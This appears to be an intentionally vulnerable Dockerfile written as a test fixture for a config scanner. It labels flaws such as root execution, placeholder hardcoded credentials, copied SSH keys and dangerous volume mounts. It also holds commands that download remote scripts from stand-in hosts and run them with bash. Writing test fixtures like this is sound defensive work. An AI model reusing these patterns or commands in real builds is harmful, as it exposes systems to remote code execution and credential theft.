# Example vulnerable Dockerfile for testing Config Scanner
# This file contains multiple security vulnerabilities intentionally

# CRITICAL: Outdated base image
FROM ubuntu:14.04

# HIGH: Running as root user
USER root

# HIGH: Exposed ports without justification
EXPOSE 22 80 443 3306 5432 8080 9000

# CRITICAL: Hardcoded secrets
ENV DB_PASSWORD=super_secret_password_123
ENV API_KEY=sk_test_FAKE_KEY_FOR_TESTING_ONLY
ENV AWS_ACCESS_KEY=AKIAFAKEKEY1234EXAMPLE
ENV AWS_SECRET_KEY=FAKE_SECRET_KEY_FOR_TESTING_ONLY_1234567
ENV MYSQL_ROOT_PASSWORD=rootpass123

# HIGH: Using ADD instead of COPY (less secure)
ADD https://example.com/malicious-script.sh /tmp/script.sh
ADD archive.tar.gz /app/

# MEDIUM: Running privileged container
# Privileged mode allows container to access host devices

# CRITICAL: Dangerous volume mounts
VOLUME ["/", "/etc", "/usr/bin"]

# HIGH: Installing packages from untrusted sources
RUN apt-get update && apt-get install -y wget curl
RUN wget http://untrusted-site.com/install.sh -O /tmp/install.sh && bash /tmp/install.sh

# HIGH: Using latest tag (unpredictable)
FROM node:latest

# HIGH: Copying sensitive files
COPY .env /app/.env
COPY id_rsa /app/.ssh/id_rsa
COPY credentials.json /app/credentials.json

# MEDIUM: Running as root in production
RUN chown -R root:root /app

# HIGH: No healthcheck
# Missing HEALTHCHECK instruction

# MEDIUM: Installing unnecessary packages
RUN apt-get install -y build-essential gcc g++ python python-dev

# CRITICAL: Exposing host network
# --network=host option would be dangerous

# HIGH: No resource limits
# Missing memory/CPU limits

WORKDIR /app

# HIGH: Running command as root
CMD ["npm", "start"]

